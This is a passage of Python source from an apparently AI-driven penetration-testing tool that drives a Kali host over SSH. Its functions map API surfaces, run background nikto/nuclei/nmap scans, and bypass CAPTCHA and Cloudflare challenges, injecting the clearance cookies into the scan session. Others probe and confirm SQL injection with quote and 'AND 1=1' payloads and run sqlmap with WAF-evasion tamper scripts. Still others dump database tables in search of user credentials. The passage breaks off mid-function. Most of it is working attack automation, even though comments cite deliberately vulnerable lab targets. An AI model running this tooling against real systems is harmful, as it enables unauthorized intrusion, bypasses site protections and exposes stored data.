                filled = re.sub(r"\{[^}]+\}", "1", filled)          # any leftover path template -> 1
                url = base + prefix + filled
                if query:
                    url += ("&" if "?" in url else "?") + _up.urlencode(query)
                body, ct = None, None
                rb = od.get("requestBody")
                if isinstance(rb, dict):
                    content = rb.get("content", {}) or {}
                    jc = content.get("application/json") or (next(iter(content.values()), None) if content else None)
                    if isinstance(jc, dict) and jc.get("schema"):
                        body, ct = json.dumps(self._schema_sample(jc["schema"], defs)), "json"
                else:
                    for p in params:                                 # swagger 2.0 body param
                        if isinstance(p, dict) and p.get("in") == "body" and p.get("schema"):
                            body, ct = json.dumps(self._schema_sample(p["schema"], defs)), "json"
                            break
                er = {"method": method.upper(), "url": url}
                if body:
                    er["body"], er["content_type"] = body, ct
                reqs.append(er)
        return reqs

    def _ingest_spec_requests(self, reqs: list) -> int:
        """Queue fully-formed API requests (method + url + JSON body) into the web_audit active-scan
        pool (self._discovered_requests -> extra_requests). Scope-guarded, deduped, capped; body
        content_type normalized to 'json' so nested-JSON insertion points fuzz every body field."""
        pool = getattr(self, "_discovered_requests", None)
        if pool is None:
            pool = self._discovered_requests = []
        seen = getattr(self, "_discovered_seen", None)
        if seen is None:
            seen = self._discovered_seen = set()
        cap = int(os.getenv("RENDER_CRAWL_MAX_REQUESTS", "120"))
        added = 0
        for r in (reqs or []):
            if not isinstance(r, dict) or len(pool) >= cap:
                continue
            vu = self._validate_url(r.get("url", ""))
            if not vu:
                continue
            m = (r.get("method") or "GET").upper()
            body = r.get("body") or ""
            key = m + " " + vu.split("#")[0] + " " + body[:80]
            if key in seen:
                continue
            seen.add(key)
            er = {"method": m, "url": vu}
            if body:
                er["body"], er["content_type"] = body, "json"
            pool.append(er)
            added += 1
        return added

    @staticmethod
    def _gql_unwrap(t):
        """Unwrap a GraphQL introspection type ref (NON_NULL/LIST wrappers) to its NAMED type."""
        seen = 0
        while isinstance(t, dict) and t.get("ofType") and seen < 8:
            t = t["ofType"]
            seen += 1
        return t if isinstance(t, dict) else {}

    def _gql_type_str(self, t) -> str:
        """Render a GraphQL introspection type ref as a GraphQL type string (Int!, [String], ...)."""
        if not isinstance(t, dict):
            return "String"
        k = t.get("kind")
        if k == "NON_NULL":
            return self._gql_type_str(t.get("ofType")) + "!"
        if k == "LIST":
            return "[" + self._gql_type_str(t.get("ofType")) + "]"
        return t.get("name") or "String"

    def _gql_sample(self, t):
        n = (self._gql_unwrap(t).get("name") or "").lower()
        if n in ("int", "float"):
            return 1
        if n == "boolean":
            return True
        if n == "id":
            return "1"
        return "test"

    def _graphql_to_requests(self, introspection: dict, gql_url: str) -> list:
        """Turn a GraphQL introspection result into CONCRETE query/mutation requests — one per
        top-level field, with its arguments passed through `variables` so the nested-JSON insertion
        points fuzz each argument. Object return types get a `{ __typename }` selection."""
        reqs: list = []
        sch = (((introspection or {}).get("data") or {}).get("__schema")) or (introspection or {}).get("__schema")
        if not isinstance(sch, dict):
            return reqs
        types = {t.get("name"): t for t in (sch.get("types") or []) if isinstance(t, dict)}
        for opkind, rootkey in (("query", "queryType"), ("mutation", "mutationType")):
            root = sch.get(rootkey)
            rt = types.get(root.get("name")) if isinstance(root, dict) else None
            if not isinstance(rt, dict):
                continue
            for fld in (rt.get("fields") or [])[:15]:
                if not isinstance(fld, dict) or not fld.get("name") or fld["name"].startswith("__"):
                    continue
                fname = fld["name"]
                decls, uses, variables = [], [], {}
                for a in (fld.get("args") or []):
                    if not isinstance(a, dict) or not a.get("name"):
                        continue
                    an = a["name"]
                    decls.append(f"${an}: {self._gql_type_str(a.get('type'))}")
                    uses.append(f"{an}: ${an}")
                    variables[an] = self._gql_sample(a.get("type"))
                base = self._gql_unwrap(fld.get("type"))
                sel = " { __typename }" if base.get("kind") in ("OBJECT", "INTERFACE", "UNION") else ""
                head = f"{opkind} op({', '.join(decls)})" if decls else f"{opkind} op"
                call = f"{fname}({', '.join(uses)})" if uses else fname
                query = f"{head} {{ {call}{sel} }}"
                reqs.append({"method": "POST", "url": gql_url,
                             "body": json.dumps({"query": query, "variables": variables}),
                             "content_type": "json"})
        return reqs

    def _tool_api_spec(self, args: dict) -> tuple[bool, str]:
        """A.3: Discover & INGEST API specs (OpenAPI/Swagger, GraphQL introspection) to map the
        REAL endpoint + parameter surface instead of guessing. Ingested endpoints go straight
        into the knowledge base so the worker tests actual routes, and the spec is DEEP-PARSED into
        concrete schema-valid requests (method+query+JSON body) queued for active web_audit fuzzing."""
        base = (self._validate_url(args.get("url", "")) or getattr(self, "target", "") or "").rstrip("/")
        # NB: ToolExecutor has no self.target (that lives on the engine) — derive host from the
        # validated base URL, not self.target, or _tool_api_spec crashes before it ever runs
        # ('ToolExecutor' object has no attribute 'target' — seen killing the whole API autorun).
        import urllib.parse as _upa
        host = _upa.urlsplit(base).netloc or base.replace("http://", "").replace("https://", "").rstrip("/")
        found, urls = [], []
        # OpenAPI / Swagger
        for path in ["/swagger.json", "/openapi.json", "/v2/api-docs", "/v3/api-docs",
                     "/api-docs", "/swagger/v1/swagger.json", "/api/swagger.json", "/api/openapi.json",
                     # NestJS/Nest-Swagger conventions (brokencrystals serves the real spec at
                     # /swagger-json — the old list missed it, so the whole API surface incl. /api/render
                     # SSRF was never loaded even though the endpoint crash was fixed):
                     "/swagger-json", "/api-json", "/openapi-json", "/docs-json", "/swagger/json"]:
            out, _, _ = self._ssh(
                f"curl -s -L --max-time 12 {self._sanitize_shell_arg(base + path)}", timeout=15)
            if out and ('"paths"' in out or '"swagger"' in out or '"openapi"' in out):
                eps = set(re.findall(r'"(/[^"{}]{1,120})"\s*:\s*\{', out))
                urls += [f"http://{host}{ep}" for ep in eps]
                found.append(f"OpenAPI/Swagger at {path}: {len(eps)} endpoints")
                # DEEP-PARSE: turn the spec into concrete schema-valid requests (per operation:
                # path params filled + query + JSON body) and queue them for active web_audit fuzzing.
                try:
                    _concrete = self._openapi_to_requests(json.loads(out), base)
                    _nq = self._ingest_spec_requests(_concrete)
                    found.append(f"  -> deep-parsed {len(_concrete)} operations into concrete requests; "
                                 f"queued {_nq} for active web_audit fuzzing (query + nested JSON body)")
                except Exception as _pe:
                    logger.debug(f"[api_spec] deep-parse failed: {_pe}")
                break
        # GraphQL introspection
        for gpath in ["/graphql", "/api/graphql", "/v1/graphql", "/query"]:
            gql = base + gpath
            # fuller introspection (fields WITH args + type refs) so we can build concrete operations.
            _tref = "{kind name ofType{kind name ofType{kind name}}}"
            _inner = ("{__schema{queryType{name} mutationType{name} types{name kind fields{name type"
                      + _tref + " args{name type" + _tref + "}}}" + "}}")
            q = '{"query":"' + _inner + '"}'
            out, _, _ = self._ssh(
                f"curl -s -L --max-time 12 -X POST -H 'Content-Type: application/json' "
                f"-d {self._sanitize_shell_arg(q)} {self._sanitize_shell_arg(gql)}", timeout=15)
            if out and '"__schema"' in out:
                types = set(re.findall(r'"name":"(\w+)"', out))
                urls.append(gql)
                found.append(f"GraphQL introspection ENABLED at {gpath} ({len(types)} types) — this is "
                             f"itself a finding (disable introspection in prod); enumerate queries/mutations")
                # DEEP: build a concrete query/mutation per top-level field (args passed via variables)
                # and queue them so the auditor fuzzes each argument via the nested-JSON insertion points.
                try:
                    _gq = self._graphql_to_requests(json.loads(out), gql)
                    _gn = self._ingest_spec_requests(_gq)
                    if _gq:
                        found.append(f"  -> built {len(_gq)} concrete GraphQL operation(s); "
                                     f"queued {_gn} for active fuzzing (args via variables)")
                except Exception as _ge:
                    logger.debug(f"[api_spec] graphql concrete-query build failed: {_ge}")
                break
        # Return endpoints as full URLs so the engine's _extract_knowledge ingests them into the KB.
        if found:
            # WIRING: also feed the spec endpoints into the web_audit active-scan pool so they are
            # actively tested (not only shown to the LLM / KB). _ingest scopes + dedups + caps.
            try:
                _n = self._ingest_browser_requests({"links": [u for u in urls if isinstance(u, str)]})
            except Exception:
                _n = 0
            tail = f"\n[+] queued {_n} spec endpoint(s) for active web_audit testing" if _n else ""
            return True, ("API surface discovered:\n" + "\n".join(found)
                          + "\nEndpoints:\n" + "\n".join(urls[:60]) + tail)
        return False, "No OpenAPI/Swagger/GraphQL spec found at the common paths."

    # -- Async background recon (#9) --
    def launch_bg(self, name: str, command: str) -> str:
        """Launch a long-running command on Kali in the BACKGROUND and return immediately with
        a job id. Lets slow recon (nikto/nuclei, ~5 min each) run while the AI keeps working
        instead of blocking the whole loop. Output is collected later by poll_bg()."""
        jobs = getattr(self, "_bg_jobs", {})
        clean = re.sub(r"\W", "", name)[:10]
        jid = f"{clean}{len(jobs)}"
        outfile = f"/tmp/scanner_bg_{jid}.out"
        out, _e, _c = self._ssh(f"nohup {command} > {outfile} 2>&1 & echo $!", timeout=15)
        pid = (out or "").strip().split("\n")[-1].strip()
        jobs[jid] = {"name": name, "pid": pid, "outfile": outfile, "done": False}
        self._bg_jobs = jobs
        return jid

    def poll_bg(self) -> list:
        """Return outputs of any background jobs that have finished since the last poll."""
        finished = []
        jobs = getattr(self, "_bg_jobs", {})
        for jid, j in list(jobs.items()):
            if j.get("done"):
                continue
            pid = str(j.get("pid", ""))
            if not pid.isdigit():
                j["done"] = True
                continue
            alive, _e, _c = self._ssh(f"kill -0 {pid} 2>/dev/null && echo ALIVE || echo DONE", timeout=10)
            if "ALIVE" not in (alive or ""):
                out, _e2, _c2 = self._ssh(f"head -c 20000 {j['outfile']} 2>/dev/null", timeout=15)
                j["done"] = True
                finished.append({"name": j["name"], "output": out or ""})
        return finished

    def _tool_recon_async(self, args: dict) -> tuple[bool, str]:
        """Launch the SLOW recon scanners (nikto + nuclei) in the background on Kali so the
        loop doesn't stall ~10 min waiting for them; their results are collected automatically."""
        target = self._validate_target(args.get("target", args.get("url", "")))
        if not target:
            return False, "ERROR: invalid target"
        st = self._sanitize_shell_arg(target)
        host = urlparse(target).netloc.split(":")[0] if "//" in target else target.split("/")[0].split(":")[0]
        sh = self._sanitize_shell_arg(host or target)
        cmds = {
            "nikto_scan":  f"nikto -h {st} -maxtime 250 -nointeractive",
            "nuclei_scan": f"nuclei -u {st} -severity critical,high,medium -silent -nc -timeout 5",
            "nmap_scan":   f"nmap -Pn -T4 --top-ports 200 -sV {sh}",
            "dns_recon":   f"sh -c 'host {sh}; dig +short ANY {sh}; dig +short TXT {sh}; dig +short MX {sh}'",
        }
        launched = [f"{name}({self.launch_bg(name, cmd)})" for name, cmd in cmds.items()]
        return True, ("[async] launched in background on Kali (nuclei+nikto+nmap+dns): " + ", ".join(launched) +
                      ". Do NOT wait — run fetch_page / sqli_probe / sqlmap_url now; results are collected automatically.")

    def _tool_solve_captcha(self, args: dict) -> tuple[bool, str]:
        """#15: detect and solve an anti-bot challenge so the scan can reach a gated app.
        reCAPTCHA/hCaptcha/Turnstile via 2captcha (CAPTCHA_API_KEY); Cloudflare JS challenge via
        FlareSolverr (FLARESOLVERR_URL). AUTHORIZED targets only; no-op unless configured."""
        import os as _os
        try:
            from agenticscanner.infra.captcha_solver import detect_captcha, CaptchaSolver, FlareSolverr
        except Exception as e:
            return False, f"ERROR: captcha module unavailable: {e}"
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: invalid URL"
        html = args.get("html", "")
        if not html:
            out, _e, _c = self._ssh(
                f"curl -s -L -m 15 -A 'Mozilla/5.0' {self._sanitize_shell_arg(url)} | head -c 40000", timeout=25)
            html = out or ""
        det = detect_captcha(html)
        ctype, sitekey = det["type"], det["sitekey"]
        if ctype == "none":
            return True, "[captcha] no CAPTCHA/anti-bot challenge detected on this page."
        api_key = _os.getenv("CAPTCHA_API_KEY", "").strip()
        flare = _os.getenv("FLARESOLVERR_URL", "").strip()
        if ctype == "cloudflare":
            if not flare:
                return False, ("[captcha] Cloudflare JS challenge detected. Set FLARESOLVERR_URL "
                               "(self-hosted FlareSolverr) in .env to bypass it.")
            sol = FlareSolverr(flare).get(url)
            if sol and sol.get("cookies"):
                # Close the loop: write the clearance cookies + matching User-Agent straight into
                # the auth jar so every subsequent request in this scan carries them automatically.
                injected = 0
                for pair in str(sol["cookies"]).split(";"):
                    k, _, v = pair.strip().partition("=")
                    if k:
                        self._auth_cookies[k] = v
                        injected += 1
                if sol.get("user_agent"):
                    self._auth_headers["User-Agent"] = sol["user_agent"]
                if getattr(self, "_engine_ref", None):
                    self._engine_ref._auth_cookies.update(self._auth_cookies)
                    self._engine_ref._auth_headers.update(self._auth_headers)
                return True, (f"[captcha] Cloudflare bypassed via FlareSolverr — {injected} clearance "
                              f"cookie(s) + User-Agent injected into the scan session; every "
                              f"subsequent request now carries them automatically.")
            return False, "[captcha] FlareSolverr did not return clearance cookies."
        if not api_key:
            return False, (f"[captcha] {ctype} detected (sitekey={sitekey or '?'}). Set CAPTCHA_API_KEY "
                           f"(2captcha) in .env to solve it automatically.")
        if not sitekey:
            return False, f"[captcha] {ctype} detected but no sitekey found in the page HTML."
        token = CaptchaSolver(api_key).solve(ctype, sitekey, url)
        if token:
            field = {"hcaptcha": "h-captcha-response", "turnstile": "cf-turnstile-response"}.get(
                ctype, "g-recaptcha-response")
            # Store the FULL token (real tokens are 300-2000 chars) so the next form POST can
            # actually submit it — curl_post/login auto-include it. Never truncate the stored value.
            self._captcha_tokens[field] = token
            if getattr(self, "_engine_ref", None):
                try:
                    self._engine_ref._captcha_tokens[field] = token
                except Exception:
                    pass
            return True, (f"[captcha] {ctype} SOLVED — token stored ({len(token)} chars) as form field "
                          f"'{field}'. It is auto-included in your next curl_post to {url}; no need to "
                          f"paste it. (preview: {token[:40]}…)")
        return False, f"[captcha] failed to solve {ctype} (check CAPTCHA_API_KEY balance/validity)."

    def _tool_web_audit(self, args: dict) -> tuple[bool, str]:
        """#14: native Burp-class deterministic web scan — crawl → passive audit → active audit
        (SQLi error/boolean/time, XSS, LFI, SSTI, cmdi, + OAST). One call finds & CONFIRMS the
        findable vulns with real evidence, so the AI never has to hand-craft payloads. Findings
        flow into the KB via _auto_detect_findings (the [WEBAUDIT_JSON] block below)."""
        import os as _os
        try:
            from agenticscanner.scanners.web_audit import run_web_audit_sync
        except Exception as e:
            return False, f"ERROR: web_audit module unavailable: {e}"
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: invalid URL"
        max_pages = min(60, max(1, int(args.get("max_pages", 25))))
        time_checks = str(args.get("time_checks", "true")).lower() not in ("false", "0", "no")
        # OAST: bridge the engine's OOB canary server to web_audit's Collaborator-style hook
        # so blind SSRF/cmdi/SQLi are caught out-of-band. Only when the OOB server is live.
        oob_adapter = None
        _oob = getattr(self, "_oob", None)
        if _oob is not None and getattr(_oob, "is_active", False) and getattr(_oob, "mode", "") == "interactsh":
            class _OASTAdapter:
                def __init__(self, o, tgt):
                    self.o, self.tgt = o, tgt

                def new_payload(self):
                    d = self.o.generate_payload("ssrf", self.tgt, "") or {}
                    cb = d.get("http_callback") or (d.get("payloads") or [""])[0]
                    cid = d.get("canary_id") or ""
                    if not cid and cb:
                        cid = cb.split("//", 1)[-1].split("/")[0].split(".")[0]
                    return cid, cb

                def check(self, token):
                    try:
                        return bool(self.o.has_interaction(token, wait_seconds=0))
                    except Exception:
                        return False
            oob_adapter = _OASTAdapter(_oob, url)
        # Forward the authenticated session (from a prior `login` / `set_auth` / solved captcha) so
        # web_audit crawls + audits the POST-LOGIN attack surface, not only public pages.
        _wa_headers = dict(self._auth_headers or {})
        if self._auth_cookies:
            _wa_headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        # Optional inline login-macro: web_audit logs in itself before crawling.
        _login = None
        if args.get("login_url") or args.get("username"):
            _login = {"url": self._validate_url(args.get("login_url", "")) or url,
                      "username": args.get("username", ""), "password": args.get("password", ""),
                      "user_field": args.get("user_field", "username"),
                      "pass_field": args.get("pass_field", "password")}
        # RENDER-CRAWL WIRING: forward endpoints the headless browser discovered (self._discovered_
        # requests, populated by browser_scan/browser_crawl) + any caller-supplied ones, so the active
        # auditor tests the JS-only attack surface too. `crawl=false` audits only seed+extras (fast
        # targeted follow-up pass after the render-crawl) instead of re-crawling the whole site.
        _extra = list(getattr(self, "_discovered_requests", []) or [])
        _arg_extra = args.get("extra_requests")
        if isinstance(_arg_extra, list):
            _extra += _arg_extra
        _crawl = str(args.get("crawl", "true")).lower() not in ("false", "0", "no")
        if _extra:
            print(f"    [web_audit] forwarding {len(_extra)} render-crawl/API endpoint(s) as active "
                  f"insertion points (crawl={_crawl})")
        data = run_web_audit_sync(url, max_pages=max_pages, time_checks=time_checks,
                                  oob=oob_adapter, proxy=_os.getenv("WEB_AUDIT_PROXY", ""),
                                  headers=_wa_headers or None, login=_login,
                                  extra_requests=(_extra or None), crawl=_crawl)
        if data.get("error"):
            return False, f"[web_audit] error: {data['error']}"
        fs = data.get("findings", [])
        # Remember web_audit's CONFIRMED SQLi params so a later sqlmap call can be FED the proven
        # param + technique. sqlmap at default level/risk often says "not injectable" on a param we
        # already VERIFIED (e.g. showforum.asp?id in the testasp run); feeding it -p/--technique and a
        # higher level fixes that. Keyed by (netloc, path).
        try:
            import urllib.parse as _upx
            _store = getattr(self, "_confirmed_sqli", None)
            if _store is None:
                _store = self._confirmed_sqli = {}
            for _f in fs:
                if _f.get("category") == "sqli" and _f.get("verified") and _f.get("param"):
                    _pu = _upx.urlsplit(_f.get("url") or url)
                    # Keep EVERY confirmed param on a path ({name: technique}), not just the last —
                    # /api/config has 4 (awsBucket, sql, googlemaps, config). Storing only one made
                    # the sqlmap hint feed a param absent from the URL, so sqlmap skipped the target.
                    _store.setdefault((_pu.netloc, _pu.path), {})[_f.get("param")] = _f.get("technique", "")
        except Exception:
            pass
        # Capture ALL confirmed exploitable (endpoint, param, payload-context) so the deterministic
        # LFI/cmdi/SSTI drivers can DEEPEN them (multi-file read / `id`) without the LLM. Mirrors
        # _confirmed_sqli but for the code/file-read classes.
        try:
            _exp = getattr(self, "_confirmed_exploitable", None)
            if _exp is None:
                _exp = self._confirmed_exploitable = []
            _seen_exp = {(x["category"], x["url"], x["param"]) for x in _exp}
            for _f in fs:
                _c = (_f.get("category") or "").lower()
                if (_f.get("verified") and _f.get("param") and _c in (
                        "lfi", "path_traversal", "file_read", "ssti", "rce",
                        "cmdi", "command_injection", "code_injection", "ssrf")):
                    _rec = {"category": _c, "url": _f.get("url") or url, "param": _f.get("param"),
                            "technique": _f.get("technique", ""), "evidence": _f.get("evidence", "")}
                    if (_rec["category"], _rec["url"], _rec["param"]) not in _seen_exp:
                        _exp.append(_rec)
                        _seen_exp.add((_rec["category"], _rec["url"], _rec["param"]))
        except Exception:
            pass
        hi = [f for f in fs if f.get("severity") in ("critical", "high")]
        lines = [f"[web_audit] crawled {data.get('pages',0)} pages, tested "
                 f"{data.get('insertion_points',0)} insertion points -> {len(fs)} findings "
                 f"({len(hi)} high/critical)."]
        for f in fs[:25]:
            lines.append(f"  [{f['severity']}] {f['category']}/{f['technique']} "
                         f"param={f.get('param') or '-'} {'[VERIFIED]' if f.get('verified') else ''} "
                         f"{f.get('url','')} :: {f.get('evidence','')[:120]}")
        # Surface every crawled URL so _extract_knowledge's Full-URLs regex seeds kb.urls_discovered.
        # These include robots.txt/sitemap hidden paths (e.g. a CTF stage dir) that carry no finding
        # of their own — without this the engine never learns they exist (multi-stage progression).
        disc = data.get("discovered", [])
        if disc:
            lines.append(f"[web_audit] discovered {len(disc)} crawled URLs "
                         f"(incl. robots/sitemap hidden paths):")
            for u in disc[:60]:
                lines.append(f"  {u}")
        lines.append("[WEBAUDIT_JSON]" + json.dumps(fs) + "[/WEBAUDIT_JSON]")
        return (len(hi) > 0), "\n".join(lines)

    # -- Exploit --
    def _curl_sqli_probe(self, url: str) -> tuple[str, str]:
        """Fast (~a few seconds) curl-based SQLi pre-check, BEFORE the heavy sqlmap run:
        error-based (append a single quote) + boolean differential (AND 1=1 vs AND 1=2).
        Returns (verdict, evidence), verdict in {injectable, maybe, clean, error}. Cheap
        triage so a 300s sqlmap run is not wasted on a non-injectable parameter."""
        try:
            if "?" not in url or "=" not in url.split("?", 1)[1]:
                return "error", "no key=value parameter to probe"
            base, query = url.split("?", 1)
            parts = query.split("&")
            key, val = parts[0].split("=", 1)
            rest = "&".join(parts[1:])
            import urllib.parse as _up

            def build(v):
                q = key + "=" + _up.quote(v, safe="")
                return base + "?" + (q + "&" + rest if rest else q)

            variants = {"base": val, "quote": val + "'",
                        "true": val + " AND 1=1", "false": val + " AND 1=2"}
            _auth = self._get_cookie_flag() + self._get_auth_header_flags()   # authenticated SQLi probe
            body = {}
            for name, v in variants.items():
                out, _e, _c = self._ssh(
                    f"curl -s -m 8 -A 'Mozilla/5.0'{_auth} {self._sanitize_shell_arg(build(v))} | head -c 20000",
                    timeout=15)
                body[name] = out or ""
            SQL_ERR = re.compile(
                r"SQL syntax|mysql_fetch|valid MySQL result|ORA-\d{4,}|ODBC .*Driver|OLE DB|"
                r"Unclosed quotation mark|quoted string not properly terminated|Incorrect syntax near|"
                r"SQLSTATE|pg_query|syntax error at or near|Microsoft OLE DB|Warning:\s*mysqli|"
                r"System\.Data\.SqlClient|SQLServer JDBC", re.IGNORECASE)
            base_err = bool(SQL_ERR.search(body["base"]))
            if SQL_ERR.search(body["quote"]) and not base_err:
                return "injectable", "error-based: a DB error appeared after appending a single quote"
            lb, lt, lf = len(body["base"]), len(body["true"]), len(body["false"])

            def close(a, b):
                return abs(a - b) <= max(40, 0.02 * max(a, b, 1))

            if lb and close(lb, lt) and not close(lt, lf) and abs(lt - lf) > max(60, 0.05 * max(lt, lf, 1)):
                return "injectable", f"boolean-diff: base={lb} true(1=1)={lt} false(1=2)={lf} (true==base, false differs)"
            if SQL_ERR.search(body["quote"]) or base_err:
                return "maybe", "a SQL error signature is present (context unclear)"
            return "clean", f"no error, no boolean difference (base={lb} true={lt} false={lf})"
        except Exception as e:
            return "error", f"probe failed: {e}"

    def _tool_sqli_probe(self, args: dict) -> tuple[bool, str]:
        """Fast standalone SQLi triage (curl error-based + boolean differential). Call this
        BEFORE sqlmap to decide if a parameter is worth a full (slow) sqlmap run."""
        url = self._validate_url(args.get("url", ""), require_params=True)
        if not url:
            return False, "ERROR: need a URL with ?param=value"
        verdict, ev = self._curl_sqli_probe(url)
        return verdict in ("injectable", "maybe"), f"[sqli_probe:{verdict}] {ev}\nURL: {url}"

    def _sqlmap_confirmed_hint(self, url: str) -> Optional[dict]:
        """If web_audit already VERIFIED a SQLi on this URL's endpoint (same netloc+path), return
        {param, technique} so the sqlmap call can be focused on the proven param/vector."""
        store = getattr(self, "_confirmed_sqli", None)
        if not store:
            return None
        try:
            import urllib.parse as _up
            pu = _up.urlsplit(url)
            entry = store.get((pu.netloc, pu.path))
            if not entry:
                return None
            qkeys = set(_up.parse_qs(pu.query).keys())
            # Prefer a confirmed param that is ACTUALLY present in this URL's query string — feeding
            # sqlmap `-p <param>` for a param not in the URL makes it skip the whole target with
            # "all testable parameters ... are not present within the given request data".
            for _p, _tech in entry.items():
                if _p in qkeys:
                    return {"param": _p, "technique": _tech}
            # None of the confirmed params are in this URL — return the first and flag that the
            # caller must ADD it to the URL so sqlmap has something to test.
            for _p, _tech in entry.items():
                return {"param": _p, "technique": _tech, "absent": True}
            return None
        except Exception:
            return None

    def _sqlmap_confirmed_flags(self, hint: Optional[dict]) -> str:
        """Turn a web_audit-confirmed SQLi hint into focused sqlmap flags: -p <param> (test only the
        proven param) + --technique=<B/T/E/U> (only the proven vector — faster and stops sqlmap giving
        up at default settings on a param we KNOW is injectable)."""
        if not hint:
            return ""
        parts = []
        p = hint.get("param") or ""
        if p and re.match(r"^[\w.\[\]-]{1,64}$", p):     # single, safe param name only
            parts.append(f"-p {self._sanitize_shell_arg(p)}")
        tech = (hint.get("technique") or "").lower()
        t = ("B" if "boolean" in tech else "T" if "time" in tech else "U" if "union" in tech
             else "BE" if ("error" in tech or "quote" in tech) else "")
        if t:
            parts.append(f"--technique={t}")
        return " ".join(parts)

    def _tool_sqlmap_url(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""), require_params=True)
        if not url:
            return False, "ERROR: Invalid URL or missing ?param=value. Use sqlmap_forms instead."
        level = min(5, max(1, int(args.get("level", 3))))
        risk = min(3, max(1, int(args.get("risk", 2))))
        tamper = re.sub(r'[^a-zA-Z0-9_,]', '', args.get("tamper", ""))
        # Auto-inject WAF-specific tamper if none provided
        if not tamper:
            tamper = re.sub(r'[^a-zA-Z0-9_,]', '', self._waf_sqlmap_tamper())
        tamper_flag = f"--tamper={tamper}" if tamper else ""
        # Fast pre-probe: on a clearly-'clean' param run only a LIGHT sqlmap pass (so blind /
        # non-boolean contexts aren't missed entirely, but a dead param no longer costs 300s);
        # otherwise run the full test. The probe verdict is prepended so the AI sees it too.
        probe_verdict, probe_ev = self._curl_sqli_probe(url)
        # web_audit already PROVED this endpoint's param injectable? Then NEVER downgrade to the light
        # level-1 pass, and focus sqlmap on the proven param + technique so it doesn't give up at
        # default settings (the "not injectable" miss seen on testasp showforum/showthread).
        _hint = self._sqlmap_confirmed_hint(url)
        # If the proven param isn't in this URL, ADD it so sqlmap actually tests the confirmed param
        # instead of skipping ("...parameters are not present within the given request data").
        if _hint and _hint.get("absent") and _hint.get("param") and re.match(r"^[\w.\[\]-]{1,64}$", _hint["param"]):
            url = f"{url}{'&' if '?' in url else '?'}{_hint['param']}=1"
        _conf_flags = self._sqlmap_confirmed_flags(_hint)
        if _hint:
            eff_level, eff_risk, eff_timeout = max(level, 4), max(risk, 2), 300
        elif probe_verdict == "clean":
            eff_level, eff_risk, eff_timeout = 1, 1, 120
        else:
            eff_level, eff_risk, eff_timeout = level, risk, 300
        # Wrap sqlmap in a Kali-side `timeout` (a bit under the SSH budget) so it is killed
        # cleanly and its partial output is flushed — instead of the SSH layer hard-killing it
        # and orphaning the process. Combined with the SSH executor's partial-output drain, an
        # injection confirmed early is no longer lost when sqlmap overruns on a WAF'd target.
        kali_to = max(60, eff_timeout - 15)
        out, err, code = self._ssh(
            f"timeout {kali_to} sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --level={eff_level} --risk={eff_risk} "
            f"{_conf_flags} --batch --random-agent --threads=5 --timeout=15 {tamper_flag} 2>/dev/null",
            timeout=eff_timeout)
        _cn = f"[fed web_audit-confirmed param '{_hint.get('param')}' -> {_conf_flags}] " if _hint else ""
        result = f"{_cn}[sqli_probe:{probe_verdict}] {probe_ev}\n" + self._truncate(out or err)
        # Determine success: sqlmap found injection vs just ran without results.
        # Also recognise the injection TABLE and a resumed stored session — on a re-run
        # sqlmap prints "resumed the following injection point(s)" + Parameter/Type/Payload
        # instead of the first-run "is injectable" phrasing (this was scored as a miss).
        found_injection = bool(re.search(
            r"is vulnerable|identified the following injection|parameter .+ is .+ injectable|"
            r"resumed the following injection point|sqlmap resumed|"
            r"Parameter:\s*'?\w+'?\s*\((?:GET|POST|COOKIE|URI)|"
            r"do you want to exploit this SQL injection",
            result, re.IGNORECASE
        ))
        not_injectable = bool(re.search(
            r"might not be injectable|not appear.* injectable|does not appear to be dynamic|all tested parameters do not appear",
            result, re.IGNORECASE
        ))
        success = found_injection and not (not_injectable and not found_injection)
        return success, result

    def _tool_sqlmap_forms(self, args: dict) -> tuple[bool, str]:
        target = self._validate_url(args.get("target", ""))
        if not target:
            return False, "ERROR: Invalid target URL"
        out, err, code = self._ssh(
            f"sqlmap -u {self._sanitize_shell_arg(target)}{self._sqlmap_auth_flags()} --forms --batch --crawl=3 --random-agent --threads=5 --timeout=15 2>/dev/null",
            timeout=300)
        return True, self._truncate(out or err)

    def _tool_sqlmap_post(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        data = args.get("data", "")
        out, err, code = self._ssh(
            f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --data={self._sanitize_shell_arg(data)} --batch --random-agent --level=3 --risk=2 --threads=5 --timeout=15 2>/dev/null",
            timeout=600)
        return True, self._truncate(out or err)

    def _tool_sqlmap_dump(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        table = args.get("table", "")
        db = args.get("db", "")
        # If web_audit already CONFIRMED the SQLi here, feed sqlmap the proven param/technique + a
        # higher level so the --dbs step can actually FIND the injection (at default level/risk it
        # said "not injectable" on a param we had verified, e.g. testasp showforum.asp?id).
        _hint = self._sqlmap_confirmed_hint(url)
        if _hint and _hint.get("absent") and _hint.get("param") and re.match(r"^[\w.\[\]-]{1,64}$", _hint["param"]):
            url = f"{url}{'&' if '?' in url else '?'}{_hint['param']}=1"
        _cf = self._sqlmap_confirmed_flags(_hint)
        _lvl = "--level=5 --risk=3 " if _hint else ""
        # Phase 1: List databases
        out_dbs, err_dbs, _ = self._ssh(
            f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} {_cf} {_lvl}--batch --random-agent --dbs --timeout=15 2>/dev/null",
            timeout=int(os.getenv("SQLMAP_DBS_TIMEOUT_S", "240")))   # 120s wasn't enough to FIND the injection at level 5
        result = (out_dbs or err_dbs or "")
        # Phase 2: If table specified, dump it; otherwise try to find users/credentials
        if table and db:
            out_dump, err_dump, _ = self._ssh(
                f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent -D {self._sanitize_shell_arg(db)} -T {self._sanitize_shell_arg(table)} --dump --timeout=15 2>/dev/null", timeout=300)
            result += "\n--- TABLE DUMP ---\n" + (out_dump or err_dump or "")
        elif db:
            out_tables, err_tables, _ = self._ssh(
